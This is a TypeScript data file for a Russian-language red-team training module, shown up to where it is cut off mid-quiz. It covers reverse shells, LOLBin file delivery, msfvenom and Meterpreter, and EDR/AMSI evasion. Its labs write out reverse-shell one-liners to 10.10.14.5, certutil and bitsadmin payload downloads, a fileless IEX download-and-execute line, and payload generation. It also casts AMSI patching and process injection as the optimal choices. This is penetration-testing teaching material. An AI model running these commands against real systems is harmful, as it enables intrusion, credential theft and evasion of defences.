import type { CurriculumModule } from '../types';

export const MODULE_13_DATA: CurriculumModule = {
  moduleId: 'mod_13_shells_payloads_metasploit_and_transfers',
  moduleNumber: 13,
  track: 'red',
  sectorId: 2,
  title: 'Сетевые оболочки, пейлоады, LOLBins и Metasploit Framework',
  subtitle: 'Reverse vs Bind Shell, TTY upgrade, LOLBins certutil/bitsadmin/IEX, Staged vs Stageless msfvenom, multi/handler, EDR evasion и Unhooking',
  estimatedMinutes: 75,
  examXp: 500,
  completionMessage: 'МОДУЛЬ 13 ЗАВЕРШЕН! Ты подчинил сетевые оболочки и доставку полезных нагрузок: от стабилизации TTY и обхода межсетевых экранов через LOLBins до виртуозной работы с msfvenom, Meterpreter и техниками обхода EDR-хуков!',
  lessons: [
    {
      lessonId: 'les_13_1',
      title: '13.1. Анатомия сетевых оболочек: Reverse vs Bind Shell и TTY-стабилизация',
      screens: [
        {
          screenId: '13_1_s1',
          title: 'Разница концепций: Reverse Shell против Bind Shell и поведение брандмауэров',
          content: 'Сетевая командная оболочка (Shell) перенаправляет стандартные потоки ввода-вывода (stdin/stdout/stderr) через сетевой сокет TCP или UDP. Выбор архитектуры подключения определяет успех пробития сетевого периметра.',
          bullets: [
            '**Bind Shell (Прямое подключение):** Целевая система открывает локальный слушающий порт и привязывает к нему cmd.exe или /bin/sh. Атакующий подключается к этому порту. Недостатки: почти всегда блокируется входящим брандмауэром (Stateful Firewall) и недоступен за NAT без проброса портов.',
            '**Reverse Shell (Обратное подключение):** Слушатель поднимается на машине атакующего, а целевая машина инициирует исходящее соединение. Межсетевые экраны и шлюзы NAT обычно разрешают исходящий трафик на популярные порты (80 HTTP, 443 HTTPS, 53 DNS).',
            '**Однострочники Linux:** `bash -i >& /dev/tcp/10.10.14.5/4444 0>&1`, `nc -e /bin/sh 10.10.14.5 4444`, `python3 -c "import socket,subprocess,os;s=socket.socket(...)"`.',
            '**Однострочники Windows:** Использование PowerShell-сокетов `Net.Sockets.TCPClient` или вызов cmd через именованные каналы.'
          ]
        },
        {
          screenId: '13_1_s2',
          title: 'Проблема dumb-терминала и пошаговая стабилизация TTY (TTY Upgrade)',
          content: 'По умолчанию пойманный через Netcat реверс-шелл является ограниченным (dumb terminal). Он лишен поддержки автодополнения Tab, истории команд (стрелки вверх/вниз), текстовых редакторов (nano, vim) и завершается аварийно при случайном нажатии Ctrl+C.',
          bullets: [
            '**Шаг 1: Порождение PTY:** В пойманном шелле вызывается интерпретатор Python для создания псевдотерминала: `python3 -c \'import pty; pty.spawn("/bin/bash")\'`.',
            '**Шаг 2: Фоновый режим и raw-терминал:** Нажатие `Ctrl+Z` переводит сессию Netcat в фоновый режим. На локальной машине выполняется `stty raw -echo; fg`. Это отключает локальное эхо и возвращает управление шеллу.',
            '**Шаг 3: Переменные окружения и геометрия:** Внутри восстановленного шелла выполняются команды `export TERM=xterm-256color` и `stty rows <R> columns <C>`, выравнивающие размер буфера терминала под окно консоли.'
          ]
        }
      ],
      interactive: {
        type: 'cli_builder',
        title: 'Лаба 13.1: Сборка команд управления оболочками и стабилизации терминала',
        rounds: [
          {
            roundId: 'r13_1_1',
            title: 'Раунд 1: Запуск слушателя сетевых подключений Netcat',
            scenario: 'Поднимите слушающий сокет Netcat на порту 4444 с подробным выводом и цифровыми адресами без резолвинга DNS',
            affinityTag: 'red',
            terminalContext: 'Подготовка локального порта для приема входящей сессии Reverse Shell.',
            targetCommand: 'nc -lvnp 4444',
            tokensPool: ['nc', '-lvnp', '4444', '-p', 'listen', 'connect', 'tcp', '80'],
            successOutput: 'Listening on 0.0.0.0 4444\n[+] Слушатель готов к приему входящего обратного подключения.',
            explanation: 'Ключи -l (listen), -v (verbose), -n (numeric only), -p (port) запускают надежный листенер на порту 4444.'
          },
          {
            roundId: 'r13_1_2',
            title: 'Раунд 2: Запуск интерактивного реверс-шелла через псевдоустройство /dev/tcp',
            scenario: 'Соберите классический однострочник Bash для отправки сессии на хост 10.10.14.5 порт 4444 с объединением потоков',
            affinityTag: 'red',
            terminalContext: 'Выполнение пейлоада через уязвимость Command Injection в веб-приложении.',
            targetCommand: 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1',
            tokensPool: ['bash', '-i', '>&', '/dev/tcp/10.10.14.5/4444', '0>&1', '|', 'sh', '2>&1', 'exec'],
            successOutput: 'Connection received on 10.10.14.5 4444\n[+] Сессия командной строки Bash успешно доставлена.',
            explanation: 'bash -i запускает интерактивный режим, >& перенаправляет stdout и stderr в сетевой сокет, а 0>&1 подключает stdin.'
          },
          {
            roundId: 'r13_1_3',
            title: 'Раунд 3: Инициализация псевдотерминала через модуль pty в Python',
            scenario: 'Вызовите Python 3 для спавна полноценного TTY-процесса /bin/bash внутри ограниченного шелла',
            affinityTag: 'red',
            terminalContext: 'Пойманный dumb-шелл не поддерживает интерактивные программы и завершается от Ctrl+C.',
            targetCommand: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
            tokensPool: ['python3', '-c', "'import pty; pty.spawn(\"/bin/bash\")'", 'perl', 'ruby', 'sh', '-i'],
            successOutput: 'developer@target:~$ \n[+] Псевдотерминал pty успешно инициализирован.',
            explanation: 'Модуль pty создает псевдотерминал, позволяющий процессам внутри шелла взаимодействовать с терминальным драйвером.'
          },
          {
            roundId: 'r13_1_4',
            title: 'Раунд 4: Перевод терминала в RAW-режим и возврат сессии на передний план',
            scenario: 'После нажатия Ctrl+Z переведите локальный шелл в режим без эхосимволов и верните фоновый Netcat',
            affinityTag: 'red',
            terminalContext: 'Локальная консоль оператора перехватывает нажатия Tab и Ctrl+C.',
            targetCommand: 'stty raw -echo ; fg',
            tokensPool: ['stty', 'raw', '-echo', ';', 'fg', 'bg', 'reset', 'clear', 'export'],
            successOutput: '[+] Локальный терминал переведен в raw-режим, сессия вернулась на передний план.',
            explanation: 'stty raw -echo отключает локальную буферизацию ввода, а fg возвращает приостановленный фоновый процесс netcat.'
          }
        ]
      }
    },
    {
      lessonId: 'les_13_2',
      title: '13.2. Доставка файлов и Living off the Land (LOLBins)',
      screens: [
        {
          screenId: '13_2_s1',
          title: 'Методы быстрой доставки файлов и эксфильтрации в целевую среду',
          content: 'После получения первичного доступа оператору требуется доставить скрипты разведки (linpeas, winPEAS) и утилиты. Установка сторонних FTP/SSH-клиентов на целевой машине невозможна, поэтому используются встроенные механизмы ОС.',
          bullets: [
            '**HTTP-сервер Python:** Команда `python3 -m http.server 8000` на машине атакующего поднимает легковесный веб-сервер для отдачи файлов.',
            '**SMB-сервер Impacket:** `impacket-smbserver share $(pwd) -smb2support` позволяет монтировать каталог атакующего в Windows как сетевой диск `\\\\10.10.14.5\\share` без авторизации.',
            '**Передача текстом через Base64:** Для небольших скриптов файл кодируется в base64, копируется через буфер обмена и декодируется на хосте: `echo "..." | base64 -d > script.sh`.',
            '**Штатные утилиты загрузки Linux:** `curl -o file http://...` и `wget http://...`.'
          ]
        },
        {
          screenId: '13_2_s2',
          title: 'Windows LOLBins: certutil, bitsadmin, rundll32 и бесфайловый IEX',
          content: 'LOLBins (Living off the Land Binaries) — легитимные системные исполняемые файлы Windows, подписанные Microsoft, которые могут быть использованы атакующими для скачивания, исполнения кода и обхода Application Whitelisting.',
          bullets: [
            '**certutil.exe:** Утилита работы с сертификатами. Команда `certutil -urlcache -split -f http://10.10.14.5/agent.exe agent.exe` скачивает произвольный файл по протоколу HTTP.',
            '**bitsadmin.exe:** Фоновая служба интеллектуальной передачи файлов. Скачивает файлы в фоновом режиме даже при выходе пользователя из системы.',
            '**rundll32.exe:** Запуск экспортируемых функций динамических библиотек: `rundll32.exe evil.dll,EntryPoint`.',
            '**Бесфайловый запуск (Fileless Execution):** Команда `IEX (New-Object Net.WebClient).DownloadString(\'http://10.10.14.5/recon.ps1\')` загружает скрипт PowerShell прямо в оперативную память процесса без записи артефактов на жесткий диск.'
          ]
        }
      ],
      interactive: {
        type: 'cli_builder',
        title: 'Лаба 13.2: Сборка команд скрытной доставки файлов и LOLBins',
        rounds: [
          {
            roundId: 'r13_2_1',
            title: 'Раунд 1: Запуск временного SMB-сервера через Impacket',
            scenario: 'Разверните общедоступную шару tools для раздачи файлов из каталога /opt/tools с поддержкой SMBv2',
            affinityTag: 'red',
            terminalContext: 'Организация сетевой папки для загрузки утилит на хосты Windows.',
            targetCommand: 'impacket-smbserver tools /opt/tools -smb2support',
            tokensPool: ['impacket-smbserver', 'tools', '/opt/tools', '-smb2support', '-smb1', 'share', 'python', 'serve'],
            successOutput: '[*] Configured SMB server, waiting for connections on port 445...\n[+] SMB-шара активна.',
            explanation: 'impacket-smbserver создает виртуальную шару, позволяя хостам Windows запускать софт напрямую командой \\\\ip\\share\\tool.exe.'
          },
          {
            roundId: 'r13_2_2',
            title: 'Раунд 2: Скачивание пейлоада через системный LOLBin certutil',
            scenario: 'Скачайте файл payload.exe с сервера 10.10.14.5:8000 через certutil с ключами сброса кэша и принудительной перезаписи',
            affinityTag: 'red',
            terminalContext: 'Доставка бинарника в среде Windows при отсутствии curl и PowerShell.',
            targetCommand: 'certutil -urlcache -split -f http://10.10.14.5:8000/payload.exe payload.exe',
            tokensPool: ['certutil', '-urlcache', '-split', '-f', 'http://10.10.14.5:8000/payload.exe', 'payload.exe', 'bitsadmin', 'curl', 'wget'],
            successOutput: '****  Online  ****\nCertUtil: -URLCache command completed successfully.\n[+] Файл payload.exe загружен.',
            explanation: 'certutil с флагами -urlcache -split -f скачивает файл по HTTP, минуя ограничения стандартного браузера.'
          },
          {
            roundId: 'r13_2_3',
            title: 'Раунд 3: Бесфайловая загрузка и выполнение скрипта в оперативной памяти (IEX)',
            scenario: 'Загрузите и исполните скрипт recon.ps1 по HTTP без сохранения на диск через Invoke-Expression и WebClient',
            affinityTag: 'red',
            terminalContext: 'Обход антивирусных проверок записи на диск (On-Disk AV Scanners).',
            targetCommand: 'IEX (New-Object Net.WebClient).DownloadString(\'http://10.10.14.5:8000/recon.ps1\')',
            tokensPool: ['IEX', '(New-Object', 'Net.WebClient).DownloadString(\'http://10.10.14.5:8000/recon.ps1\')', 'Invoke-WebRequest', 'Start-Process', 'cat'],
            successOutput: '[+] Скрипт recon.ps1 успешно скачан в оперативную память и запущен интерпретатором.',
            explanation: 'Метод DownloadString возвращает код скрипта в виде строки, которую командлет IEX (Invoke-Expression) немедленно выполняет.'
          },
          {
            roundId: 'r13_2_4',
            title: 'Раунд 4: Доставка файла через фоновую службу BITSAdmin',
            scenario: 'Создайте задачу передачи myjob в BITSAdmin с наивысшим приоритетом foreground для загрузки agent.exe в C:\\Temp',
            affinityTag: 'red',
            terminalContext: 'Использование легитимной службы Background Intelligent Transfer Service.',
            targetCommand: 'bitsadmin /transfer myjob /download /priority foreground http://10.10.14.5/agent.exe C:\\Temp\\agent.exe',
            tokensPool: ['bitsadmin', '/transfer', 'myjob', '/download', '/priority', 'foreground', 'http://10.10.14.5/agent.exe', 'C:\\Temp\\agent.exe', 'certutil', 'copy'],
            successOutput: 'Transfer complete.\n[+] Файл agent.exe успешно скачан службой BITS.',
            explanation: 'bitsadmin использует системную службу фоновой загрузки обновлений Windows для скачивания произвольных файлов.'
          }
        ]
      }
    },
    {
      lessonId: 'les_13_3',
      title: '13.3. Metasploit Framework: msfvenom, модули и Meterpreter',
      screens: [
        {
          screenId: '13_3_s1',
          title: 'Архитектура фреймворка Metasploit и генерация нагрузок в msfvenom',
          content: 'Metasploit Framework (MSF) — крупнейшая платформа для разработки, тестирования и автоматизации эксплойтов. Модульная архитектура включает Exploit, Payload, Auxiliary, Post, NOP и Encoder.',
          bullets: [
            '**Staged нагрузки (слэш в имени):** Например, `windows/x64/meterpreter/reverse_tcp`. Пересылается компактный stager, который соединяется с листененером и подгружает оставшиеся стадии Meterpreter в память. Идеален при жестких ограничениях размера буфера эксплойта.',
            '**Stageless нагрузки (подчеркивание в имени):** Например, `windows/x64/meterpreter_reverse_tcp` или `shell_reverse_tcp`. Представляет собой единый монолитный файл, содержащий весь исполняемый код. Более устойчив в нестабильных сетях.',
            '**Синтаксис msfvenom:** `msfvenom -p <payload> LHOST=<IP> LPORT=<PORT> -f <format> -o <filename>`. Поддерживает форматы exe, elf, raw, war, aspx, msi.',
            '**Энкодеры (shikata_ga_nai):** Исторически создавались для исключения нулевых байт (bad characters), в современных ОС не являются надежным средством обхода антивирусов.'
          ]
        },
        {
          screenId: '13_3_s2',
          title: 'Оболочка Meterpreter: post-exploitation, миграция процессов и пивотинг',
          content: 'Meterpreter — продвинутая интерактивная нагрузка, исполняющаяся целиком в памяти с использованием технологии Reflective DLL Injection (не оставляет следов на диске).',
          bullets: [
            '**Базовые команды:** `sysinfo` — архитектура и ОС хоста, `getuid` — текущий пользователь, `getsystem` — автоматическая эскалация до SYSTEM через именованные каналы.',
            '**Миграция процессов (migrate):** Команда `migrate <PID>` или `migrate -N explorer.exe` переносит шелл из нестабильного или подозрительного процесса в долгоживущий системный процесс.',
            '**Сбор учетных данных:** Команды `hashdump` и интеграция с расширением `kiwi` (Mimikatz) позволяют выгружать хэши SAM и пароли прямо из памяти LSASS.',
            '**Внутренний пивотинг (autoroute):** Модуль `post/multi/manage/autoroute` прокладывает маршрут к скрытым подсетям жертвы через созданную сессию Meterpreter.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 50,
        visualDescription: 'Запуск multi/handler принимает входящий Staged-запрос с удаленного узла. Stager подгружает вторую стадию Meterpreter в оперативную память процесса rundll32.exe. Оператор выполняет команду migrate в процесс svchost.exe, маскируя сетевую активность под системную службу Windows.',
        voiceoverText: 'Staged-нагрузка позволяет обойти ограничения на размер буфера при переполнении стека. После успешного подключения первой стадией critical-шаг — немедленная миграция в стабильный системный процесс.'
      },
      interactive: {
        type: 'practical_lab',
        title: 'Лаба 13.3: Практика работы с msfvenom, multi/handler и Meterpreter',
        steps: [
          {
            stepNumber: 1,
            title: 'Генерация исполняемого файла reverse_tcp через msfvenom',
            instruction: 'Сгенерируйте 64-битный исполняемый файл Windows Staged Meterpreter для адреса LHOST=10.10.14.5 и порта LPORT=4444',
            command: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o payload.exe',
            os: 'linux'
          },
          {
            stepNumber: 2,
            title: 'Активация универсального обработчика multi/handler в msfconsole',
            instruction: 'Запустите модуль перехвата входящих подключений Metasploit',
            command: 'use exploit/multi/handler',
            os: 'linux'
          },
          {
            stepNumber: 3,
            title: 'Настройка полезной нагрузки в обработчике',
            instruction: 'Установите соответствующий тип полезной нагрузки для перехвата сгенерированного пейлоада',
            command: 'set payload windows/x64/meterpreter/reverse_tcp',
            os: 'linux'
          },
          {
            stepNumber: 4,
            title: 'Миграция сессии Meterpreter в стабильный процесс проводника',
            instruction: 'После получения активной сессии перенесите внедренную DLL в процесс explorer.exe по его имени',
            command: 'migrate -N explorer.exe',
            os: 'windows'
          }
        ]
      }
    },
    {
      lessonId: 'les_13_4',
      title: '13.4. Обход AV/EDR, Userland Hooks и правила OpSec',
      screens: [
        {
          screenId: '13_4_s1',
          title: 'Экосистема защиты: AMSI, ETW и перехваты функций (Userland Hooks)',
          content: 'Современные решения Endpoint Detection & Response (EDR) не полагаются на статические сигнатуры файлов. Они внедряют свои динамические библиотеки (DLL) во все создаваемые процессы пользовательского режима.',
          bullets: [
            '**Userland Hooking:** EDR переписывает первые байты критических API-функций в библиотеке `ntdll.dll` (например, `NtAllocateVirtualMemory`, `NtProtectVirtualMemory`, `NtWriteVirtualMemory`) на безусловный переход `jmp` в код модуля антивируса. Любая подозрительная аллокация памяти анализируется до вызова ядра.',
            '**AMSI (Antimalware Scan Interface):** Интерфейс, передающий скрипты PowerShell, JScript, VBScript и макросы Office в антивирус в момент распаковки прямо перед исполнением.',
            '**ETW (Event Tracing for Windows):** Системная подсистема телеметрии, регистрирующая вызовы функций создания потоков, загрузки сборок .NET и сетевых сокетов.'
          ]
        },
        {
          screenId: '13_4_s2',
          title: 'Техники EDR Evasion: Direct Syscalls, Unhooking, Sleep Mask и OpSec',
          content: 'Для успешной работы в средах с современным EDR Red Team использует низкоуровневые техники обхода перехватов.',
          bullets: [
            '**Direct Syscalls:** Загрузчик не вызывает функции ntdll.dll, а помещает номер системного вызова (SSN, System Service Number) напрямую в регистр EAX и вызывает инструкцию ассемблера `syscall`. Хуки EDR в userland полностью обходятся.',
            '**DLL Unhooking:** Загрузка чистой копии `ntdll.dll` с диска (`C:\\Windows\\System32\\ntdll.dll`) или проекции `\\KnownDlls` и перезапись секции `.text` в памяти текущего процесса для затирания хуков EDR.',
            '**Sleep Mask:** Шифрование собственного бинарника в памяти (XOR/RC4/AES) на время ожидания команды (sleep), чтобы скрыть сигнатуры от сканеров памяти (In-Memory Scanners).',
            '**Правила OpSec:** Не внедряться в критические процессы (lsass.exe, spoolsv.exe); предпочитать малозаметные системные процессы (`RuntimeBroker.exe`, `smartscreen.exe`); использовать HTTPS с доверенными сертификатами.'
          ]
        }
      ],
      interactive: {
        type: 'vector_triage',
        title: 'Лаба 13.4: Выбор тактики обхода средств защиты и поддержание OpSec',
        scenarios: [
          {
            scenarioId: 'm13_vt_1',
            title: 'Сценарий 1: EDR перехватил NtProtectVirtualMemory через Userland Hook в ntdll.dll',
            roleBadge: 'RED TEAM // EXPLOIT PLAN',
            affinityTag: 'red',
            context: 'При попытке изменить права страницы памяти на PAGE_EXECUTE_READWRITE процесс полезной нагрузки блокируется EDR-агентом из-за inline-хука (JMP) в ntdll.dll.',
            options: [
              {
                optionId: 'opt_13_1_a',
                label: 'Применить Direct Syscalls (прямой системный вызов) или динамический пересчет SSN через утилиту SysWhispers / HellsGate в обход ntdll.dll',
                metricsBadge: 'Успех: 10/10 | Обход EDR: ПОЛНЫЙ | Исполнение в Ring 0',
                isOptimal: true,
                consequenceLog: '[+] Прямой syscall выполнен в обход хуков EDR в userland. Память выделена, полезная нагрузка запущена.',
                explanation: 'Direct Syscalls выполняют ассемблерную инструкцию syscall напрямую, не вызывая перехваченный пролог функции в ntdll.dll.'
              },
              {
                optionId: 'opt_13_1_b',
                label: 'Повторить попытку вызова VirtualProtect через стандартную утилиту cmd.exe',
                metricsBadge: 'Успех: 0/10 | Детект: МГНОВЕННЫЙ | Блокировка',
                isOptimal: false,
                consequenceLog: '[-] EDR зафиксировал повторное срабатывание хука и изолировал хост от корпоративной сети.',
                explanation: 'cmd.exe использует те же системные библиотеки ntdll.dll, где установлены перехваты EDR.'
              }
            ]
          },
          {
            scenarioId: 'm13_vt_2',
            title: 'Сценарий 2: Блокировка полезной нагрузки скриптовым сканером AMSI',
            roleBadge: 'RED TEAM // EXPLOIT PLAN',
            affinityTag: 'red',
            context: 'При вставке скрипта реверс-шелла в консоль PowerShell антивирус Defender выводит сообщение: "This script contains malicious content and has been blocked by your antivirus software".',
            options: [
              {
                optionId: 'opt_13_2_a',
                label: 'Применить патч памяти AMSI (AMSI Memory Patching в amsi.dll на функцию AmsiScanBuffer) или запустить обфусцированную версию нагрузки',
                metricsBadge: 'Успех: 9/10 | Обход AMSI: ЭФФЕКТИВНЫЙ | Выполнение в памяти',
                isOptimal: true,
                consequenceLog: '[+] Функция AmsiScanBuffer запатчена в памяти процесса. Скрипт шелла выполнен без детекта.',
                explanation: 'Патчинг байт возврата ошибки (например, HRESULT S_OK с AMSI_RESULT_CLEAN) в amsi.dll отключает сканирование текущей сессии.'
              },
              {
                optionId: 'opt_13_2_b',
                label: 'Сохранить скрипт в файл exploit.bat и запустить его двойным кликом мыши',
                metricsBadge: 'Успех: 1/10 | Детект: СИГНАТУРНЫЙ | Файл помещен в карантин',
                isOptimal: false,
                consequenceLog: '[-] Антивирус мгновенно заблокировал файл на этапе записи на диск.',
                explanation: 'Запись вредоносного скрипта на диск активирует сигнатурный файловый сканер антивируса.'
              }
            ]
          },
          {
            scenarioId: 'm13_vt_3',
            title: 'Сценарий 3: Выбор целевого процесса для инъекции кода (Process Injection)',
            roleBadge: 'RED TEAM // EXPLOIT PLAN',
            affinityTag: 'red',
            context: 'Требуется внедрить полезную нагрузку шелла в существующий процесс Windows для обеспечения скрытного присутствия.',
            options: [
              {
                optionId: 'opt_13_3_a',
                label: 'Внедрить код в малозаметный пользовательский процесс RuntimeBroker.exe или svchost.exe текущей сессии с использованием технологии Early Bird APC Queue',
                metricsBadge: 'Успех: 10/10 | OpSec: ВЫСОКИЙ | Маскировка под ОС',
                isOptimal: true,
                consequenceLog: '[+] Нагрузка исполняется внутри доверенного процесса RuntimeBroker.exe. Сетевой трафик выглядит легитимным.',
                explanation: 'Процессы вроде RuntimeBroker регулярно создают сетевые соединения и вызовы RPC, поэтому привлекают минимум внимания SOC.'
              },
              {
                optionId: 'opt_13_3_b',
                label: 'Выполнить инъекцию напрямую в память критического системного процесса lsass.exe',
                metricsBadge: 'Успех: 2/10 | Алерты SIEM: КРИТИЧЕСКИЕ | Атака сорвана',
                isOptimal: false,
                consequenceLog: '[-] Sysmon Event ID 10 зафиксировал подозрительный доступ к памяти LSASS. Аналитик немедленно изолировал узел.',
                explanation: 'Любое вмешательство в память процесса LSASS находится под пристальным наблюдением EDR и правил корреляции SIEM.'
              }
            ]
          },
          {
            scenarioId: 'm13_vt_4',
            title: 'Сценарий 4: Брандмауэр блокирует обратные подключения на порт 4444',
            roleBadge: 'RED TEAM // EXPLOIT PLAN',
            affinityTag: 'red',
            context: 'Корпоративный межсетевой экран блокирует любые исходящие соединения на нестандартные порты, разрешая только порты 80, 443 и 53.',
            options: [
              {
                optionId: 'opt_13_4_a',
                label: 'Перенастроить листенер на порт 443 TCP с использованием валидного TLS-шифрования трафика Meterpreter',
                metricsBadge: 'Успех: 10/10 | Пробитие фаервола: ПОЛНОЕ | Шифрование трафика',
                isOptimal: true,
                consequenceLog: '[+] Сессия успешно установлена через порт 443 HTTPS. Инспекция трафика шлюзом не выявила аномалий.',
                explanation: 'Порт 443 (HTTPS) стандартно открыт во всех корпоративных сетях, а TLS-шифрование исключает обнаружение по сигнатурам протокола.'
              },
              {
                optionId: 'opt_13_4_b',
                label: 'Переключиться на использование Bind Shell на порту 8080 на целевой машине',
                metricsBadge: 'Успех: 0/10 | Блокировка: ВХОДЯЩИЙ БРАНДМАУЭР',
                isOptimal: false,
                consequenceLog: '[-] Входящее подключение отбито внешним шлюзом и локальным Windows Defender Firewall.',
                explanation: 'Bind Shell требует прямого входящего подключения, которое почти всегда блокируется внешними маршрутизаторами и NAT.'
              }
            ]
          }
        ]
      }
    }
  ],
  quiz: [
    {
      id: 'q13_1',
      question: 'В чем ключевое преимущество Reverse Shell перед Bind Shell при эксплуатации удаленного узла в корпоративной сети?',
      options: [
        'Reverse Shell инициирует исходящее подключение, которое обычно разрешено межсетевыми экранами и трансляцией адресов (NAT)',
        'Reverse Shell не требует наличия командного интерпретатора на целевой системе',
        'Bind Shell шифрует весь сетевой трафик ключом RSA 4096',
        'Reverse Shell работает исключительно по безопасному протоколу ICMP'
      ],
      correctIndex: 0,
      explanation: 'Большинство брандмауэров блокируют входящие несанкционированные порты (Bind Shell), но разрешают исходящие соединения на порты 80, 443, 53.',
      topicTags: ['reverse-shell', 'bind-shell', 'firewalls']
    },
    {
      id: 'q13_2',
      question: 'Какой однострочник на Python используется для инициализации псевдотерминала (PTY) внутри ограниченного Netcat dumb-шелла?',
      options: [
        'python3 -c \'import pty; pty.spawn("/bin/bash")\'',
        'python3 -m SimpleHTTPServer 80',
        'python3 -c "import socket; socket.bind()"',
        'python3 -c "import os; os.system(\'ps aux\')"'
      ],
      correctIndex: 0,
      explanation: 'Модуль pty создает псевдотерминал, возвращающий интерактивные возможности терминала Linux.',
      topicTags: ['tty-upgrade', 'python', 'shells']
    },
    {
      id: 'q13_3',
      question: 'Какая комбинация команд локального терминала после нажатия Ctrl+Z переводит консоль в raw-режим и возвращает фоновый Netcat на передний план?',
      options: ['stty raw -echo ; fg', 'reset ; bg', 'clear ; jobs', 'stty echo ; exit'],
      correctIndex: 0,
      explanation: 'stty raw -echo отключает обработку спецсимволов терминалом хоста, а fg возвращает сессию шелла.',
      topicTags: ['tty-upgrade', 'stty', 'linux-cli']
    },
    {
      id: 'q13_4',
      question: 'Какой легитимный бинарник Windows (LOLBin) позволяет скачать файл по HTTP одной командой без использования PowerShell?',
      options: ['certutil.exe', 'notepad.exe', 'explorer.exe', 'taskmgr.exe'],
      correctIndex: 0,
      explanation: 'certutil.exe -urlcache -split -f скачивает произвольный файл по указанному URL в локальную файловую систему.',
      topicTags: ['lolbins', 'certutil', 'file-transfers']
    },
    {
      id: 'q13_5',
      question: 'Какая конструкция PowerShell используется для бесфайловой (fileless) загрузки и немедленного исполнения скрипта в оперативной памяти?',
      options: [
        'IEX (New-Object Net.WebClient).DownloadString(\'http://url/script.ps1\')',
        'Get-Content script.ps1 | Out-File C:\\temp.ps1',
        'Start-Process notepad.exe http://url/script.ps1',
        'Invoke-WebRequest -Uri http://url/script.ps1 -OutFile C:\\script.ps1'
      ],
      correctIndex: 0,
      explanation: 'Метод DownloadString загружает код в строку памяти, а Invoke-Expression (IEX) исполняет его без создания файла на диске.',
      topicTags: ['powershell', 'fileless', 'lolbins']
    },
    {
      id: 'q13_6',
      question: 'В чем разница в именовании Staged и Stageless полезных нагрузок в Metasploit Framework (msfvenom)?',
      options: [
        'Staged нагрузки содержат слэш в типе шелла (meterpreter/reverse_tcp), а Stageless разделяются подчеркиванием (meterpreter_reverse_tcp)',
        'Stageless нагрузки всегда начинаются с префикса staged_',
        'Staged нагрузки доступны только для операционной системы Linux',
        'Именование полезных нагрузок ничем не отличается'
      ],
      correctIndex: 0,
      explanation: 'Слэш (payload/type) указывает на поэтапную загрузку (Staged), а подчеркивание (payload_type) — на монолитный бинарник (Stageless).',
      topicTags: ['msfvenom', 'metasploit', 'payloads']
    },
    {
      id: 'q13_7',
      question: 'Какое преимущество имеет Stageless-нагрузка перед Staged-нагрузкой в реальных пентест-операциях?',
      options: [
        'Она более устойчива в нестабильных сетях, так как не требует скачивания второй стадии полезной нагрузки по сети',
        'Она всегда меньше по размеру в 10 раз',
        'Она никогда не обнаруживается статическими сигнатурами антивирусов',
        'Она работает без указания адреса LHOST'
      ],
      correctIndex: 0,
      explanation: 'Монолитная нагрузка исполняется сразу после запуска и не оборвется при сетевой задержке на этапе скачивания стейджа.',
      topicTags: ['payloads', 'msfvenom', 'metasploit']
    },
    {
      id: 'q13_8',
      question: 'Какая команда в консоли Meterpreter переносит внедренную сессию из текущего процесса в другой процесс операционной системы?',
      options: ['migrate', 'inject', 'pivot', 'spawn'],
      correctIndex: 0,
      explanation: 'Команда migrate переносит Reflective DLL Meterpreter в целевой процесс по его PID или имени (например, migrate -N explorer.exe).',
      topicTags: ['meterpreter', 'migration', 'process-injection']
    },
    {
      id: 'q13_9',
      question: 'Что представляет собой механизм Userland Hooking, применяемый большинством современных EDR-систем?',
      options: [
        'Подмена первых байт критических функций WinAPI в ntdll.dll на инструкцию перехода (JMP) в библиотеку антивируса',
        'Удаление исполняемых файлов из каталога System32',
        'Отключение протокола TCP/IP при обнаружении аномалий',
        'Блокировка клавиатурного ввода пользователя'
      ],
      correctIndex: 0,
      explanation: 'EDR модифицирует пролог функций ntdll.dll в памяти каждого процесса для перехвата параметров до передачи вызова ядру.',
      topicTags: ['edr', 'userland-hooking', 'ntdll']
    },
    {
      id: 'q13_10',
      question: 'Какая техника EDR Evasion обходит Userland-хуки антивируса за счет непосредственного помещения номера вызова (SSN) в регистр EAX и выполнения syscall в ассемблере?',
      options: ['Direct Syscalls', 'DLL Hijacking', 'Process Hollowing', 'Pass-the-Hash'],
      correctIndex: 0,
      explanation: 'Direct Syscalls обращается к ядру операционной системы напрямую через инструкцию syscall, не вызывая модифицированную ntdll.dll.',
      topicTags: ['direct-syscalls', 'edr-evasion', 'asm']
    },
    {
      id: 'q13_11',
      question: 'В чем заключается техника DLL Unhooking при обходе защитных механизмов EDR?',
      options: [
        'Перезапись модифицированной секции .text библиотеки ntdll.dll в оперативной памяти оригинальными байтами с диска',
        'Удаление всех DLL-файлов из системного каталога Windows',
        'Остановка службы Windows Defender через sc stop',
        'Переименование библиотеки ntdll.dll в kernel32.dll'
      ],
      correctIndex: 0,
      explanation: 'DLL Unhooking восстанавливает нетронутый код системных вызовов в памяти процесса, затирая переходы (JMP) агента безопасности.',
      topicTags: ['unhooking', 'edr-evasion', 'ntdll']
    },
    {
      id: 'q13_12',
      question: 'Какая системная компонента Windows сканирует динамически исполняемые скрипты PowerShell, VBScript и макросы перед их исполнением в памяти?',
      options: ['AMSI (Antimalware Scan Interface)', 'BitLocker', 'AppLocker', 'UAC'],
      correctIndex: 0,
      explanation: 'AMSI интегрирован в интерпретаторы Windows для передачи распакованных и деобфусцированных скриптов в антивирусный движок.',
      topicTags: ['amsi', 'powershell', 'defense']
    },
    {
      id: 'q13_13',
      question: 'Какая техника маскировки пейлоадов шифрует код полезной нагрузки в оперативной памяти на период засыпания (Sleep) между beacon-сигналами?',
      options: ['Sleep Mask', 'Code Signing', 'Process Doppelganging', 'Token Stealing'],
      correctIndex: 0,
      explanation: 'Sleep Mask зашифровывает тело импланта в памяти на время паузы, скрывая сигнатуры от периодических сканеров ОЗУ.',
      topicTags: ['sleep-mask', 'memory-evasion', 'c2']
    },
    {
      id: 'q13_14',
      question: 'Какая утилита из состава Impacket позволяет поднять локальный SMB-сервер для отдачи инструментов без настройки учетных записей Windows?',
      options: ['impacket-smbserver', 'impacket-psexec', 'impacket-wmiexec', 'impacket-secretsdump'],
      correctIndex: 0,
      explanation: 'impacket-smbserver быстро поднимает SMB-шару на машине пентестера с поддержкой анонимного гостевого входа.',
      topicTags: ['impacket', 'smb', 'file-transfers']
    },
    {
      id: 'q13_15',
